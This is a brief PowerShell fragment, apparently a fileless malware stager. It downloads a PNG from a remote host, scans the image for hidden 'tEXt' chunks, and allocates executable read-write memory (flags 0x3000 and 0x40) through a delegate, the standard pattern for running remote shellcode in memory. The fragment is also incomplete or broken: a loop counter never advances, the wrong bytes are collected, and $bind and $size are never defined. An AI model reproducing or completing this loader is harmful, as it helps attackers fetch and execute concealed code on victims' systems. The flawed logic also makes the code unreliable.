$c=New-Object Net.WebClient
$p=$c.DownloadData('https://images.example/a.png')
while($i -lt $p.Length){
$t=[Text.Encoding]::ASCII.GetString($p,$i+4,4)
if($t -eq 'tEXt'){$s+=$t}
if($t -eq 'IEND'){break}}
$mem=$bind.Invoke([IntPtr]::Zero,[UIntPtr]$size,[uint32]0x3000,[uint32]0x40)
